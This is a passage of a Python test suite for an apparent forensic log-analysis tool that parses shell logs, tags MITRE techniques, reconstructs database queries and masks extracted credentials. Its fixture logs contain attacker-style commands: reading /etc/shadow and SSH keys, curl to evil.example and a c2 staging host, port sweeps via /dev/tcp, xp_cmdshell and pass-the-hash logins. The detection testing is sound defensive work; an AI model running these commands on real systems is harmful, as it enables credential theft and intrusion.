                self.assertGreaterEqual(ne["summary"]["linux_ad_alerts"], 5, ne["summary"])

                lnx_items = [it for it in ne["items"] if it["source_host"] == "lnx01"]
                krb_alerts = [it for it in lnx_items if it["alert_tag"] == "LINUX->KERBEROS"]
                self.assertGreaterEqual(len(krb_alerts), 2, lnx_items)
                self.assertTrue(any(it["severity"] == "critical" for it in krb_alerts), krb_alerts)
                for tag in ("LINUX->WINRM", "LINUX->SMB", "LINUX->LDAP"):
                    self.assertTrue(any(it["alert_tag"] == tag and it["linux_ad_alert"] for it in lnx_items), f"missing {tag} in {lnx_items}")

                win_krb = [it for it in ne["items"] if it["source_host"] == "wkst01" and it["protocol"] == "kerberos"]
                self.assertTrue(win_krb, ne["items"])
                self.assertTrue(all(not it["linux_ad_alert"] for it in win_krb), win_krb)

    def test_mitre_override_none_clears_default_markings(self) -> None:
        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_none_mk_") as tmp:
            db_p = os.path.join(tmp, "none_mk.db")
            log_p = os.path.join(tmp, "none_mk.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-16 15:00:00 cat /etc/shadow\n")
                fh.write("2026-12-16 15:01:00 curl https://evil.example/a\n")
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                self.assertEqual(len(evs), 2)
                shadow_ev = next(e for e in evs if "/etc/shadow" in e["text"])
                eid = shadow_ev["id"]
                self.assertTrue(shadow_ev["mitre_techniques"], shadow_ev)

                # Initially present in findings_only, mitre_filter, and mitre_breakdown
                self.assertIn(eid, {e["id"] for e in db.list_events(findings_only=True)["events"]})
                first_tid = shadow_ev["mitre_attack"][0]["id"]
                self.assertIn(eid, {e["id"] for e in db.list_events(mitre_filter=first_tid)["events"]})
                mb_before = db.get_mitre_breakdown()
                self.assertTrue(any(t["id"] == first_tid for t in mb_before["techniques"]))

                # Clear all markings using NONE sentinel
                det = db.update_event_attributes(eid, mitre_override="NONE")["event"]
                self.assertEqual(det["mitre_override"], "NONE")
                self.assertTrue(det["verified"])
                self.assertEqual(det["mitre_attack"], [])
                self.assertEqual(det["mitre_techniques"], "")
                self.assertEqual(det["severity"], "info")

                # Removed from findings_only, mitre_filter, mitre_breakdown, and export_report.findings
                self.assertNotIn(eid, {e["id"] for e in db.list_events(findings_only=True)["events"]})
                self.assertNotIn(eid, {e["id"] for e in db.list_events(mitre_filter=first_tid)["events"]})
                mb_after = db.get_mitre_breakdown()
                self.assertFalse(any(t["id"] == first_tid for t in mb_after["techniques"]), mb_after["techniques"])
                rep = db.export_report()
                self.assertNotIn(eid, {f.event.event_id for f in rep.findings})
                # Event itself remains active in list_events
                self.assertIn(eid, {e["id"] for e in db.list_events()["events"]})

                # Bulk NONE clear + reset back to auto
                curl_ev = next(e for e in evs if "curl" in e["text"])
                db.update_events_bulk([curl_ev["id"]], mitre_override="NONE")
                self.assertEqual(db.get_event_detail(curl_ev["id"])["event"]["mitre_override"], "NONE")
                self.assertEqual(db.list_events(findings_only=True)["total"], 0)

                db.update_event_attributes(eid, mitre_override="")
                restored = db.get_event_detail(eid)["event"]
                self.assertEqual(restored["mitre_override"], "")
                self.assertTrue(restored["mitre_techniques"])
                self.assertIn(eid, {e["id"] for e in db.list_events(findings_only=True)["events"]})

    def test_dbquery_multivar_concat_prose_guard_and_node_traces_none(self) -> None:
        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_qa_reg_") as tmp:
            db_p = os.path.join(tmp, "reg.db")
            csv_p = os.path.join(tmp, "events.csv")
            with open(csv_p, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,user,cmd\n")
                fh.write("2026-12-16 16:00:00,lin01,deploy,\"q1='SELECT username, password_hash '\"\n")
                fh.write("2026-12-16 16:00:01,lin01,deploy,\"q2='FROM public.users WHERE is_admin = true;'\"\n")
                fh.write("2026-12-16 16:00:02,lin01,deploy,\"PGPASSWORD='PgSecret!99' psql -h 10.10.0.50 -p 5432 -U postgres -d prod_db -c \"\"$q1$q2\"\"\"\n")
                fh.write("2026-12-16 16:01:00,lin01,deploy,\"echo 'Please select an option from the menu and update your profile where needed'\"\n")
                fh.write("2026-12-16 16:02:00,lin01,deploy,\"sudo -u root cat /etc/shadow\"\n")

            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", csv_p,
                 "--db", db_p, "--ts-col", "ts", "--host-col", "host",
                 "--user-col", "user", "--event-col", "cmd", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                dbq = db.get_db_queries()
                items = dbq["items"]
                # Prose line must NOT match SQL
                self.assertFalse(
                    any("update your profile" in it.get("reconstructed_query", "").lower() for it in items),
                    items,
                )
                # Multi-event multi-var concatenation must stitch q1 + q2 + psql
                pg = next((it for it in items if it.get("db_host") == "10.10.0.50"), None)
                self.assertIsNotNone(pg, items)
                self.assertTrue(pg["is_concatenated"], pg)
                self.assertEqual(pg["concat_method"], "multi_event_var", pg)
                self.assertEqual(pg["fragment_count"], 3, pg)
                self.assertEqual(pg["db_port"], "5432", pg)
                self.assertEqual(pg["db_user"], "postgres", pg)
                self.assertTrue(any("PGPASSWORD='PgSecret!99'" in c for c in pg["db_creds"]), pg["db_creds"])
                self.assertIn("SELECT username, password_hash FROM public.users WHERE is_admin = true;", pg["reconstructed_query"])

                # node_traces export clears mitre_techniques, rule_name, and resets severity to info for NONE override
                shadow_ev = next(e for e in db.list_events()["events"] if "/etc/shadow" in e["text"])
                node_rec = db.add_node("host", "lin01", severity="high", manual=True)
                db.add_trace_step("TRACE-QA-NONE", stage="cred", summary="shadow read", event_id=shadow_ev["id"], node_id=node_rec["id"], rule_id="shadow_rule", severity="critical")
                db.update_event_attributes(shadow_ev["id"], mitre_override="NONE")

                nt_json = os.path.join(tmp, "node_traces_none.json")
                db.export_extract(scope="node_traces", node_id=node_rec["id"], fmt="json", out_path=nt_json)
                with open(nt_json, "r", encoding="utf-8") as fh:
                    payload = json.load(fh)
                step = next(s for s in payload["steps"] if s["event_id"] == shadow_ev["id"])
                self.assertEqual(step["mitre_techniques"], "")
                self.assertEqual(step["rule_name"], "")
                self.assertEqual(step["severity"], "info")

            # Windows CSV stored inside Linux /tmp/... must NOT pollute origin_os or trigger LINUX->KERBEROS
            win_csv = os.path.join(tmp, "win_events.csv")
            win_db_p = os.path.join(tmp, "win_tmp_path.db")
            with open(win_csv, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,user,cmd\n")
                fh.write("2026-12-16 16:05:00,WIN-DC01,CORP\\Administrator,\"C:\\Windows\\System32\\klist.exe\"\n")
                fh.write("2026-12-16 16:08:00,WIN-DC01,CORP\\sqlsvc,\"sqlcmd -S 10.10.0.52\\PROD,1433 -U sa -P SqlAdm!n1 -Q \"\"EXEC xp_cmdshell 'whoami'\"\"\"\n")
            p_win = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", win_csv,
                 "--db", win_db_p, "--ts-col", "ts", "--host-col", "host",
                 "--user-col", "user", "--event-col", "cmd", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_win.returncode, 0, p_win.stderr)
            with trace_db.TraceGraphDB(win_db_p) as wdb:
                wne = wdb.get_connections_and_enum()
                wk = next(it for it in wne["items"] if it["protocol"] == "kerberos")
                self.assertEqual(wk["origin_os"], "windows", wk)
                self.assertFalse(wk["linux_ad_alert"], wk)
                self.assertEqual(wk["alert_tag"], "", wk)

    def test_host_os_cli_db_persistence_rescan_and_conn_enum_override(self) -> None:
        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_host_os_") as tmp:
            db_p = os.path.join(tmp, "os.db")
            lin_csv = os.path.join(tmp, "lin.csv")
            win_csv = os.path.join(tmp, "win.csv")
            with open(lin_csv, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,cmd\n")
                fh.write("2026-12-16 17:00:00,ambig-lin,\"klist\"\n")
            with open(win_csv, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,cmd\n")
                fh.write("2026-12-16 17:01:00,ambig-win,\"klist\"\n")
                fh.write("2026-12-16 17:01:05,ambig-win,\"echo /tmp/test\"\n")

            # Invalid --host-os exits with code 2
            p_bad = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", lin_csv, "--db", db_p, "--host-os", "bogus", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_bad.returncode, 2, p_bad.stderr)

            # Ingest ambiguous Linux host with --host-os linux
            p_lin = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", lin_csv, "--db", db_p,
                 "--ts-col", "ts", "--host-col", "host", "--event-col", "cmd",
                 "--host-os", "linux", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_lin.returncode, 0, p_lin.stderr)

            # Ingest ambiguous Windows host, then override via --set-host-os ambig-win=windows
            p_win = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", win_csv, "--db", db_p,
                 "--ts-col", "ts", "--host-col", "host", "--event-col", "cmd",
                 "--set-host-os", "ambig-win=windows", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_win.returncode, 0, p_win.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                os_map = db.get_host_os_map()
                self.assertEqual(os_map, {"ambig-lin": "linux", "ambig-win": "windows"})

                # Rescan cleanup must preserve host_metadata
                db.clear_auto_derived()
                self.assertEqual(db.get_host_os_map(), {"ambig-lin": "linux", "ambig-win": "windows"})

                hosts_by_name = {h["host"]: h for h in db.list_hosts()}
                self.assertEqual(hosts_by_name["ambig-lin"]["os_type"], "linux")
                self.assertEqual(hosts_by_name["ambig-lin"]["os_source"], "manual")
                self.assertEqual(hosts_by_name["ambig-win"]["os_type"], "windows")
                self.assertEqual(hosts_by_name["ambig-win"]["os_source"], "manual")

                ne = db.get_connections_and_enum()
                lin_krb = next(it for it in ne["items"] if it["source_host"] == "ambig-lin" and it["protocol"] == "kerberos")
                self.assertEqual(lin_krb["origin_os"], "linux")
                self.assertEqual(lin_krb["origin_os_source"], "manual")
                self.assertTrue(lin_krb["linux_ad_alert"], lin_krb)
                self.assertEqual(lin_krb["alert_tag"], "LINUX->KERBEROS")

                win_krb = next(it for it in ne["items"] if it["source_host"] == "ambig-win" and it["protocol"] == "kerberos")
                self.assertEqual(win_krb["origin_os"], "windows")
                self.assertEqual(win_krb["origin_os_source"], "manual")
                self.assertFalse(win_krb["linux_ad_alert"], win_krb)

                # Clear override via auto -> reverts to heuristic inference
                db.set_host_os("ambig-win", "auto")
                hosts_after = {h["host"]: h for h in db.list_hosts()}
                self.assertEqual(hosts_after["ambig-win"]["os_type"], "linux")
                self.assertEqual(hosts_after["ambig-win"]["os_source"], "auto")

            # JSON-RPC roundtrip for set_host_os
            rpc_proc = subprocess.Popen(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                text=True, env=env,
            )
            assert rpc_proc.stdin is not None and rpc_proc.stdout is not None
            req = json.dumps({"id": 1, "method": "set_host_os", "params": {"host": "ambig-win", "os_type": "windows"}})
            rpc_proc.stdin.write(req + "\n")
            rpc_proc.stdin.flush()
            resp = json.loads(rpc_proc.stdout.readline())
            rpc_proc.stdin.close()
            rpc_proc.wait(timeout=5)
            self.assertNotIn("error", resp, resp)
            res = resp["result"]
            self.assertEqual(res["os_type"], "windows")
            self.assertEqual(res["os_source"], "manual")
            rpc_hosts = {h["host"]: h for h in res["hosts"]}
            self.assertEqual(rpc_hosts["ambig-win"]["os_type"], "windows")
            self.assertEqual(rpc_hosts["ambig-win"]["os_source"], "manual")

    def test_contacted_endpoints_conns_loops_and_exports(self) -> None:
        import csv as _csv

        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_ep_scope_") as tmp:
            db_p = os.path.join(tmp, "scope.db")
            csv_p = os.path.join(tmp, "scope.csv")
            with open(csv_p, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,user,cmd\n")
                fh.write('2026-12-16 18:00:00,lin01,deploy,"for h in 10.10.0.21 10.10.0.22 db01.corp.local; do ssh -p 2222 root@$h hostname; done"\n')
                fh.write('2026-12-16 18:01:00,lin01,deploy,"for ip in 10.0.3.{1..5}; do nc -zv $ip 22; done"\n')
                fh.write('2026-12-16 18:02:00,lin01,deploy,"for p in 22 445 3389; do timeout 1 bash -c ""echo >/dev/tcp/10.10.0.50/$p""; done"\n')
                fh.write('2026-12-16 18:03:00,lin01,deploy,"while read h; do ssh admin@$h id; done < hosts.txt"\n')
                fh.write('2026-12-16 18:04:00,lin01,deploy,"curl https://c2.invalid:8443/stage"\n')
                fh.write('2026-12-16 18:05:00,win01,CORP\\sa,"sqlcmd -S 10.10.0.52\\PROD,1433 -U sa"\n')
                fh.write('2026-12-16 18:06:00,lin01,deploy,"ping -c 1 10.10.0.99"\n')

            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", csv_p, "--db", db_p,
                 "--ts-col", "ts", "--host-col", "host", "--user-col", "user",
                 "--event-col", "cmd", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                eps = db.get_contacted_endpoints()
                by_ep = {r["endpoint"]: r for r in eps}
                # Explicit loop unpacked into 3 individual endpoint rows
                for tgt in ("10.10.0.21", "10.10.0.22", "db01.corp.local"):
                    self.assertIn(tgt, by_ep, by_ep.keys())
                    self.assertEqual(by_ep[tgt]["ports"], "2222", by_ep[tgt])
                    self.assertEqual(by_ep[tgt]["via_loop"], "yes")
                    self.assertIn("ssh -p 2222", by_ep[tgt]["command"])

                # Range loop compact by default, expands with expand_ranges=True
                self.assertIn("10.0.3.1-5", by_ep)
                self.assertEqual(by_ep["10.0.3.1-5"]["endpoint_type"], "ip_range")
                self.assertEqual(by_ep["10.0.3.1-5"]["ports"], "22")
                eps_exp = db.get_contacted_endpoints(expand_ranges=True)
                exp_names = {r["endpoint"] for r in eps_exp}
                for i in range(1, 6):
                    self.assertIn(f"10.0.3.{i}", exp_names)

                # Port sweep loop
                self.assertIn("10.10.0.50", by_ep)
                self.assertEqual(by_ep["10.10.0.50"]["ports"], "22,445,3389")

                # File-fed loop has blank port and uses "in file: <filename>"
                self.assertIn("in file: hosts.txt", by_ep, by_ep.keys())
                self.assertEqual(by_ep["in file: hosts.txt"]["endpoint_type"], "file_list")
                self.assertEqual(by_ep["in file: hosts.txt"]["ip_scope"], "file")
                self.assertEqual(by_ep["in file: hosts.txt"]["ports"], "")

                # Direct connections with & without port
                self.assertEqual(by_ep["c2.invalid"]["ports"], "8443")
                self.assertEqual(by_ep["10.10.0.52"]["ports"], "1433")
                self.assertEqual(by_ep["10.10.0.99"]["ports"], "")

                # Unique rollup deduplicates per (source_host, endpoint)
                uniq = db.get_contacted_endpoints(unique=True)
                u_keys = {(r["source_host"], r["endpoint"]) for r in uniq}
                self.assertEqual(len(uniq), len(u_keys))
                self.assertIn(("lin01", "10.10.0.21"), u_keys)

                # export_extract(scope="endpoints") API
                ep_ext_csv = os.path.join(tmp, "ext_ep.csv")
                r_ext = db.export_extract(scope="endpoints", fmt="csv", out_path=ep_ext_csv)
                self.assertTrue(os.path.exists(ep_ext_csv))
                self.assertEqual(r_ext["scope"], "endpoints")

            # CLI exports: CSV custom cols, JSON (omits empty ports on ping), MD, PDF, unique + expand-ranges
            ep_csv = os.path.join(tmp, "ep.csv")
            ep_json = os.path.join(tmp, "ep.json")
            ep_md = os.path.join(tmp, "ep.md")
            ep_pdf = os.path.join(tmp, "ep.pdf")
            ep_standalone = os.path.join(tmp, "ep_standalone.csv")

            for cmd in (
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_csv,
                 "--csv-columns", "ts,source_host,endpoint,ports,command", "--expand-ranges", "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_json, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_md, "--endpoints-unique", "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_pdf, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", csv_p, "--ts-col", "ts", "--host-col", "host",
                 "--user-col", "user", "--event-col", "cmd", "--export-endpoints", ep_standalone, "--no-progress"],
            ):
                p = subprocess.run(cmd, capture_output=True, text=True, env=env)
                self.assertEqual(p.returncode, 0, p.stderr)

            with open(ep_csv, "r", encoding="utf-8") as fh:
                hdr = next(_csv.reader(fh))
                self.assertEqual(hdr, ["ts", "source_host", "endpoint", "ports", "command"])
            with open(ep_json, "r", encoding="utf-8") as fh:
                jdata = json.load(fh)
            ping_row = next(r for r in jdata["endpoints"] if r["endpoint"] == "10.10.0.99")
            self.assertNotIn("ports", ping_row, ping_row)
            with open(ep_md, "r", encoding="utf-8") as fh:
                md_txt = fh.read()
            self.assertIn("10.10.0.21", md_txt)
            self.assertIn("Unique Endpoints", md_txt)
            with open(ep_pdf, "rb") as fh:
                self.assertEqual(fh.read(5), b"%PDF-")
            self.assertTrue(os.path.exists(ep_standalone))

            # RPC export_extract(scope="endpoints")
            with subprocess.Popen(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                text=True, env=env,
            ) as rpc_proc:
                assert rpc_proc.stdin is not None and rpc_proc.stdout is not None
                rpc_out = os.path.join(tmp, "rpc_ep.csv")
                req = json.dumps({"id": 1, "method": "export_extract", "params": {"scope": "endpoints", "format": "csv", "path": rpc_out}})
                rpc_proc.stdin.write(req + "\n")
                rpc_proc.stdin.flush()
                resp = json.loads(rpc_proc.stdout.readline())
                rpc_proc.stdin.close()
                rpc_proc.wait(timeout=5)
            self.assertNotIn("error", resp, resp)
            self.assertTrue(os.path.exists(rpc_out))

    def test_network_enum_fields_deep_loops_and_credentials_export(self) -> None:
        import base64 as _b64
        import csv as _csv

        raw_secrets = [
            "S3cr3tP@ss!2026",
            "CurlPass#99",
            "MysqlPass!77",
            "SmbPass$55",
            "PgPass!42",
            "SshPass!88",
            "31d6cfe0d16ae931b73c59d7e0c089c0",
            "BasicPass!11",
            "BearerTokSuperSecret99",
        ]
        basic_b64 = _b64.b64encode(b"apiuser:BasicPass!11").decode("ascii")
        raw_secrets.extend([basic_b64, "QuotedPass!9", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"])

        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_net_creds_") as tmp:
            db_p = os.path.join(tmp, "netcreds.db")
            csv_p = os.path.join(tmp, "netcreds.csv")
            with open(csv_p, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,host,user,cmd\n")
                # URI / curl with -u
                fh.write('2026-12-17 10:00:00,lin01,ops,"curl -s -u svc_curl:CurlPass#99 https://api.corp.local:8443/v1"\n')
                # impacket mssqlclient with '@' in password
                fh.write("2026-12-17 10:01:00,lin01,ops,\"mssqlclient.py 'CORP/sa:S3cr3tP@ss!2026@10.10.0.52' -windows-auth\"\n")
                # mysql -P port must NOT be mistaken for password
                fh.write('2026-12-17 10:02:00,lin01,ops,"mysql -h 10.10.0.53 -P 3307 -u dbadmin -pMysqlPass!77"\n')
                # smbclient -U user%pass
                fh.write('2026-12-17 10:03:00,lin01,ops,"smbclient //10.10.0.54/C$ -U CORP\\backup%SmbPass$55"\n')
                # evil-winrm -u -H NTLM
                fh.write('2026-12-17 10:04:00,lin01,ops,"evil-winrm -i 10.10.0.55 -u admin -H 31d6cfe0d16ae931b73c59d7e0c089c0"\n')
                # PGPASSWORD + psql
                fh.write('2026-12-17 10:05:00,lin01,ops,"PGPASSWORD=PgPass!42 psql -h 10.10.0.56 -U postgres -d app"\n')
                # sshpass -p + ssh
                fh.write('2026-12-17 10:06:00,lin01,ops,"sshpass -p SshPass!88 ssh -p 2222 deploy@10.10.0.57 id"\n')
                # Authorization Basic + Bearer
                fh.write(f'2026-12-17 10:07:00,lin01,ops,"curl -H ""Authorization: Basic {basic_b64}"" https://auth.corp.local/token"\n')
                fh.write('2026-12-17 10:08:00,lin01,ops,"curl -H ""Authorization: Bearer BearerTokSuperSecret99"" https://data.corp.local/dump"\n')
                # Deep nested bash loop
                fh.write('2026-12-17 10:09:00,lin01,ops,"for i in $(seq 1 3); do for j in $(seq 1 4); do curl -s http://10.10.$i.$j/; done; done"\n')
                # Non-cat/seq command-sub loop
                fh.write('2026-12-17 10:10:00,lin01,ops,"for h in $(dig +short corp.local); do curl -s http://$h/health; done"\n')
                # CIDR target kept intact
                fh.write('2026-12-17 10:11:00,lin01,ops,"nmap -sn 10.10.0.0/24"\n')
                # File-derived loop
                fh.write('2026-12-17 10:12:00,lin01,ops,"while read h; do ssh admin@$h uname; done < /tmp/targets_list.txt"\n')
                # File-only credential accesses
                fh.write('2026-12-17 10:13:00,lin01,ops,"cat /etc/shadow"\n')
                fh.write('2026-12-17 10:14:00,lin01,ops,"cat /root/.ssh/id_rsa"\n')
                fh.write('2026-12-17 10:15:00,lin01,ops,"grep DB /var/www/app/.env"\n')
                # Repeat curl cred for unique rollup count check
                fh.write('2026-12-17 10:16:00,lin01,ops,"curl -s -u svc_curl:CurlPass#99 https://api.corp.local:8443/v2"\n')
                # Review regression cases: mysql interactive -p dbname, quoted -p'...', and AWS env key pair
                fh.write('2026-12-17 10:17:00,lin01,ops,"mysql -h 10.10.0.58 -u root -p prod_db"\n')
                fh.write('2026-12-17 10:18:00,lin01,ops,"mysql -h 10.10.0.59 -u root -p\'QuotedPass!9\' prod_db"\n')
                fh.write('2026-12-17 10:19:00,lin01,ops,"AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY aws s3 ls"\n')

            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", csv_p, "--db", db_p,
                 "--ts-col", "ts", "--host-col", "host", "--user-col", "user",
                 "--event-col", "cmd", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                eps = db.get_contacted_endpoints()
                by_ep = {r["endpoint"]: r for r in eps}

                # Check main command extraction (just the tool name)
                self.assertEqual(by_ep["api.corp.local"]["command_used"], "curl")
                self.assertIn("svc_curl:", by_ep["api.corp.local"]["credentials"])
                self.assertEqual(by_ep["10.10.0.52"]["command_used"], "mssqlclient.py")
                self.assertIn("CORP/sa:", by_ep["10.10.0.52"]["credentials"])
                self.assertEqual(by_ep["10.10.0.53"]["command_used"], "mysql")
                self.assertEqual(by_ep["10.10.0.53"]["ports"], "3307")
                self.assertIn("dbadmin:", by_ep["10.10.0.53"]["credentials"])
                self.assertNotIn("3307", by_ep["10.10.0.53"]["credentials"])
                self.assertEqual(by_ep["10.10.0.54"]["command_used"], "smbclient")
                self.assertEqual(by_ep["10.10.0.55"]["command_used"], "evil-winrm")
                self.assertIn("ntlm:", by_ep["10.10.0.55"]["credentials"])
                self.assertEqual(by_ep["10.10.0.56"]["command_used"], "psql")
                self.assertEqual(by_ep["10.10.0.57"]["command_used"], "ssh")

                # Deep nested & cmd-sub loops use "loop: <logic>" with endpoint_type="loop_logic"
                loop_rows = [r for r in eps if r["endpoint_type"] == "loop_logic"]
                self.assertGreaterEqual(len(loop_rows), 2, eps)
                self.assertTrue(all(str(r["endpoint"]).startswith("loop: ") for r in loop_rows))
                self.assertTrue(any("for j in" in str(r["endpoint"]) for r in loop_rows), loop_rows)
                self.assertTrue(any("dig +short" in str(r["endpoint"]) for r in loop_rows), loop_rows)

                # CIDR target preserved on its own
                self.assertIn("10.10.0.0/24", by_ep)
                self.assertEqual(by_ep["10.10.0.0/24"]["endpoint_type"], "cidr")

                # File-derived loop labelled "in file: <filename>"
                self.assertIn("in file: targets_list.txt", by_ep)
                self.assertEqual(by_ep["in file: targets_list.txt"]["endpoint_type"], "file_list")
                self.assertEqual(by_ep["in file: targets_list.txt"]["ip_scope"], "file")

                # Raw secrets must NOT appear in any endpoints row
                eps_dump = json.dumps(eps)
                for sec in raw_secrets:
                    self.assertNotIn(sec, eps_dump, f"raw secret leaked in endpoints: {sec}")

                # Credential records check + file-only rule
                creds = db.get_credential_records()
                by_user = {}
                for cr in creds:
                    by_user.setdefault(cr["username"], []).append(cr)
                for expected_u in ("svc_curl", "CORP/sa", "dbadmin", "CORP\\backup", "admin", "postgres", "deploy", "apiuser", "Bearer"):
                    self.assertIn(expected_u, by_user, list(by_user.keys()))
                    self.assertTrue(by_user[expected_u][0]["obfuscated_password"], expected_u)

                # File-only accesses put filename in username & leave obfuscated_password blank
                for fname in ("shadow", "id_rsa", ".env"):
                    self.assertIn(fname, by_user, list(by_user.keys()))
                    self.assertEqual(by_user[fname][0]["obfuscated_password"], "")
                    self.assertEqual(by_user[fname][0]["cred_kind"], "cred_file")

                # Raw secrets must NOT appear in credentials rows either
                creds_dump = json.dumps(creds)
                for sec in raw_secrets:
                    self.assertNotIn(sec, creds_dump, f"raw secret leaked in creds: {sec}")

                # Unique rollup aggregates repeated svc_curl hits
                c_uniq = db.get_credential_records(unique=True)
                svc_u = next(r for r in c_uniq if r["username"] == "svc_curl")
                self.assertEqual(svc_u["hit_count"], 2)

                # Review regression assertions:
                # 1. mysql -u root -p prod_db must NOT treat prod_db as a password
                self.assertFalse(any("prod_db" in str(r["obfuscated_password"]) for r in creds), creds)
                # 2. mysql -u root -p'QuotedPass!9' MUST extract obfuscated QuotedPass!9
                root_rows = by_user.get("root", [])
                self.assertEqual(len(root_rows), 1, root_rows)
                self.assertTrue(root_rows[0]["obfuscated_password"], root_rows)
                self.assertNotIn("QuotedPass!9", root_rows[0]["obfuscated_password"])
                # 3. AWS_ACCESS_KEY_ID + AWS_SECRET_ACCESS_KEY emits a single row (no blank-secret dup)
                aws_rows = by_user.get("AKIAIOSFODNN7EXAMPLE", [])
                self.assertEqual(len(aws_rows), 1, aws_rows)
                self.assertTrue(aws_rows[0]["obfuscated_password"], aws_rows)

            # CLI exports & --list-csv-columns
            p_cols = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--list-csv-columns"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_cols.returncode, 0, p_cols.stderr)
            self.assertIn("credentials:", p_cols.stdout)
            self.assertIn("credentials_unique:", p_cols.stdout)

            cr_csv = os.path.join(tmp, "creds.csv")
            cr_json = os.path.join(tmp, "creds.json")
            cr_md = os.path.join(tmp, "creds.md")
            cr_pdf = os.path.join(tmp, "creds.pdf")
            cr_standalone = os.path.join(tmp, "creds_sa.csv")
            ep_md = os.path.join(tmp, "ep_new.md")
            ep_pdf = os.path.join(tmp, "ep_new.pdf")

            for cmd in (
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-creds", cr_csv, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-creds", cr_json, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-creds", cr_md, "--creds-unique", "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-creds", cr_pdf, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", csv_p, "--ts-col", "ts", "--host-col", "host",
                 "--user-col", "user", "--event-col", "cmd", "--export-creds", cr_standalone, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_md, "--no-progress"],
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--export-endpoints", ep_pdf, "--no-progress"],
            ):
                p = subprocess.run(cmd, capture_output=True, text=True, env=env)
                self.assertEqual(p.returncode, 0, f"{cmd}: {p.stderr}")

            # Verify no raw secret leaked in text exports
            for path_check in (cr_csv, cr_json, cr_md, cr_standalone, ep_md):
                with open(path_check, "r", encoding="utf-8") as fh:
                    blob = fh.read()
                for sec in raw_secrets:
                    self.assertNotIn(sec, blob, f"raw secret leaked in {path_check}: {sec}")

            with open(cr_json, "r", encoding="utf-8") as fh:
                cj = json.load(fh)
            shadow_j = next(r for r in cj["credentials"] if r["username"] == "shadow")
            self.assertNotIn("obfuscated_password", shadow_j, shadow_j)
            with open(cr_csv, "r", encoding="utf-8") as fh:
                cr_hdr = next(_csv.reader(fh))
            self.assertEqual(cr_hdr[:4], ["ts", "username", "obfuscated_password", "where_seen"])
            with open(cr_pdf, "rb") as fh:
                self.assertEqual(fh.read(5), b"%PDF-")
            with open(ep_pdf, "rb") as fh:
                self.assertEqual(fh.read(5), b"%PDF-")
            with open(ep_md, "r", encoding="utf-8") as fh:
                ep_md_txt = fh.read()
            self.assertIn("Command Used", ep_md_txt)
